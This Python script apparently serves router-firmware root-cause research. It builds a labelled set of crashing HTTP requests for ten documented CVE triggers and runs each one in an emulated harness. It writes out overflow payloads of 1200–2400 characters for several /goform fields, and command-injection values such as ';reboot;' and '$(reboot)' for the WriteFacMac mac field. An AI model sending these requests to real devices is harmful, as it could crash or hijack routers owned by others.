#!/usr/bin/env python3
"""Ground-truth set for the triage evaluation (plan: RCABench framing).

Documented CVE triggers for this firmware family (handler + parameter, from the offline knowledge base of the
harness-emulation work; ids and sources in triage/root_cause/README.md), written as HTTP requests to the routes registered in
httpd, in several variants each (length, parameter order, extra parameters, query string vs body, payload).
A variant is kept only if it crashes in the fork-mode harness (2 fresh runs). File name: <truth>__<variant>.raw.
Two truth granularities are written to labels.json:
  entry  one label per documented trigger (CVE + parameter)
  root   entry points into the same vulnerable helper count once (CVE-2025-5851 lanMask and the fast-setting
         `mask` entry reach the same getIPType sscanf)
Run in corebox: python3 triage/root_cause/cveset.py [outdir]"""
import json
import os
import subprocess
import sys
import tempfile

sys.path.insert(0, os.environ.get("CORE", "/core") + "/harness/web_harness")
os.environ.setdefault("QEMU", "/usr/bin/qemu-arm-static")
import triage_crashes as base  # noqa: E402

OUT = sys.argv[1] if len(sys.argv) > 1 else "/core/results/cveset"

# (truth, root label, route, vulnerable field, payload kind, other fields)
CASES = [
    ("CVE-2024-2805", "CVE-2024-2805", "SetSpeedWan", "speed_dir", "long", {"ucloud_enable": "1", "password": "x"}),
    ("CVE-2024-2812", "CVE-2024-2812", "WriteFacMac", "mac", "cmd", {}),
    ("CVE-2023-38937", "CVE-2023-38937", "SetVirtualServerCfg", "list", "long", {}),
    ("CVE-2022-43259", "CVE-2022-43259", "fast_setting_wifi_set", "timeZone", "long", {"ssid": "wifi_1", "wrlPassword": "12345678"}),
    ("CVE-2024-2813", "CVE-2024-2813", "fast_setting_wifi_set", "ssid", "long", {"timeZone": "+08:00", "wrlPassword": "12345678"}),
    ("CVE-2024-2850", "CVE-2024-2850", "saveParentControlInfo", "urls", "long", {"deviceId": "aa:bb:cc:dd:ee:ff", "enable": "1", "time": "19:00-21:00"}),
    ("CVE-2024-2850/time", "CVE-2024-2850/time", "saveParentControlInfo", "time", "long", {"deviceId": "aa:bb:cc:dd:ee:ff", "enable": "1", "urls": "x.com"}),
    ("CVE-2025-5851", "getIPType", "AdvSetLanip", "lanMask", "ip", {"lanIp": "192.168.0.1"}),
    ("FASTSET-mask", "getIPType", "fast_setting_internet_set", "mask", "ip", {"netWanType": "1", "staticIp": "1.1.1.2", "gateway": "1.1.1.1", "dns1": "8.8.8.8"}),
    ("CVE-2022-28556", "CVE-2022-28556", "SetPptpServerCfg", "startIp", "ip", {"endIp": "192.168.1.200", "serverEn": "1"}),
]
LENS = [1200, 1600, 2400]
CMDS = [";reboot;", "$(reboot)", "|reboot", "`reboot`"]


def req(route, fields, get=False, cookie=True):
    body = "&".join(f"{k}={v}" for k, v in fields)
    ck = "Cookie: password=triage\r\n" if cookie else ""
    if get:
        return (f"GET /goform/{route}?{body} HTTP/1.1\r\nHost: 192.168.0.1\r\n{ck}Connection: close\r\n\r\n").encode()
    return (f"POST /goform/{route} HTTP/1.1\r\nHost: 192.168.0.1\r\n{ck}"
            f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n"
            f"{body}").encode()


def payloads(kind):
    if kind == "cmd":
        return [("c%d" % i, "00:11:22:33:44:55" + c.replace(" ", "%20")) for i, c in enumerate(CMDS)]
    if kind == "ip":
        return [(f"l{n}", "1" * n + ".1.1.1") for n in LENS] + [(f"m{n}", "255.255." + "2" * n + ".0") for n in LENS[:1]]
    return [(f"l{n}", ("A" * n) if i % 2 == 0 else ("B" * (n // 2) + "%41" * (n // 6))) for i, n in enumerate(LENS)]


def variants(case):
    truth, root, route, field, kind, other = case
    o = list(other.items())
    for pname, val in payloads(kind):
        yield f"{pname}_post", req(route, o + [(field, val)])
        yield f"{pname}_first", req(route, [(field, val)] + o + [("x_extra", "1")])
    pname, val = payloads(kind)[0]
    yield f"{pname}_get", req(route, o + [(field, val)], get=True)


def crashes(data, oracle=True):
    fd, p = tempfile.mkstemp(dir="/tmp")
    os.write(fd, data)
    os.close(fd)
    try:
        rcs = [base.run(p, oracle=oracle)[0] for _ in range(2)]
    finally:
        os.unlink(p)
    return all(128 < rc < 160 for rc in rcs), rcs


def main():
    os.makedirs(OUT, exist_ok=True)
    labels, kept = {}, 0
    for case in CASES:
        ok_case = 0
        for vname, data in variants(case):
            ok, rcs = crashes(data)
            name = f"{case[0].replace('/', '-')}__{vname}.raw"
            if ok:
                open(os.path.join(OUT, name), "wb").write(data)
                labels[name] = {"entry": case[0], "root": case[1], "route": case[2], "field": case[3]}
                kept += 1
                ok_case += 1
            print(f"{case[0]:<20} {case[2]:<26} {case[3]:<9} {vname:<12} rc={rcs} {'KEEP' if ok else 'no crash'}",
                  flush=True)
        print(f"  -> {ok_case} crashing variants for {case[0]}")
    json.dump(labels, open(os.path.join(OUT, "labels.json"), "w"), indent=1)
    print(f"kept {kept} inputs in {OUT}")


if __name__ == "__main__":
    main()
